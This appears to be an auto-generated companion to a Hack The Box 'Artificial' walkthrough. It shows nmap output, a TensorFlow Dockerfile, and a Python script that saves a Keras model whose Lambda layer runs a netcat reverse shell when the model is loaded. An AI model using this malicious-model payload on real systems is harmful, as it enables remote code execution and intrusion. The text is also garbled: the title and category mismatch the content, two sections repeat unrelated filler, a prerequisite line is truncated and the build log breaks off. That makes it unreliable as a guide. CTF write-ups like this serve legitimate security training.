# Port scan

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0C8E40EC34D0280B`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Artificial/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Artificial/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** 

## Description

Due to the difficulty of making this equipment, we will provide you with a clear version of each step. The main demand for using docker is to solve the problem of building an environment in Python 3, which is free and compatible.

## Concept

Due to the difficulty of making this equipment, we will provide you with a clear version of each step. The main demand for using docker is to solve the problem of building an environment in Python 3, which is free and compatible.

## Objective

Reproduce the documented solution for Port scan and recover the flag.

## Prerequisites

- Install: apt-get install -y curl && \

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, curl, netcat, python, file, john, cyberchef, docker

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/Artificial]
└─$ nmap -sC -sV -Pn {target_ip} -oN ./nmap.txt
Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-12 01:18 AEST
Nmap scan report for {target_ip}
Host is up (0.32s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 7c:e4:8d:84:c5:de:91:3a:5a:2b:9d:34:ed:d6:99:17 (RSA)
|   256 83:46:2d:cf:73:6d:28:6f:11:d5:1d:b4:88:20:d6:7c (ECDSA)
|_  256 e3:18:2e:3b:40:61:b4:59:87:e8:4a:29:24:0f:6a:fc (ED25519)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://artificial.htb/
|_http-server-header: nginx/1.18.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 26.90 seconds

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
tensorflow-cpu==2.13.1

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
FROM python:3.8-slim

WORKDIR /code

RUN apt-get update && \
    apt-get install -y curl && \
    curl -k -LO https://files.pythonhosted.org/packages/65/ad/4e090ca3b4de53404df9d1247c8a371346737862cfe539e7516fd23149a4/tensorflow_cpu-2.13.1-cp38-cp38-manylinux_2_17_x86_64.manylinux2014_x86_64.whl && \
    rm -rf /var/lib/apt/lists/*

RUN pip install ./tensorflow_cpu-2.13.1-cp38-cp38-manylinux_2_17_x86_64.manylinux2014_x86_64.whl

ENTRYPOINT ["/bin/bash"]

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** https://splint.gitbook.io/cyberblog/security-research/tensorflow-remote-code-execution-with-malicious-model#getting-the-rce

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```text
import tensorflow as tf

def exploit(x):
    import os
    os.system("rm -f /tmp/f;mknod /tmp/f p;cat /tmp/f|/bin/sh -i 2>&1|nc {target_ip} 6666 >/tmp/f")
    return x

model = tf.keras.Sequential()
model.add(tf.keras.layers.Input(shape=(64,)))
model.add(tf.keras.layers.Lambda(exploit))
model.compile()
model.save("exploit.h5")
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** [root@kali] /home/kali/Artificial  
❯ docker build -t my-tf-image .
[+] Building 63.8s (8/8) FINISHED                                                                                                docker:default
 => [internal] load build definition from Dockerfile                                                                                       0.0s
 => => transferring dockerfile: 540B                                                                                                       0.0s 
 => [internal] load metadata for docker.io/library/python:3.8-slim                                                                        15.0s 
 => [internal] load .dockerignore                                                                                                          0.0s
 => => transferring context: 2B                                                                                                            0.0s 
 => [1/4] FROM docker.io/library/python:3.8-slim@sha256:1d52838af602b4b5a831beb13a0e4d073280665ea7be7f69ce2382f29c5a613f                   0.0s 
 => CACHED [2/4] WORKDIR /code

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Artificial/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Artificial/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
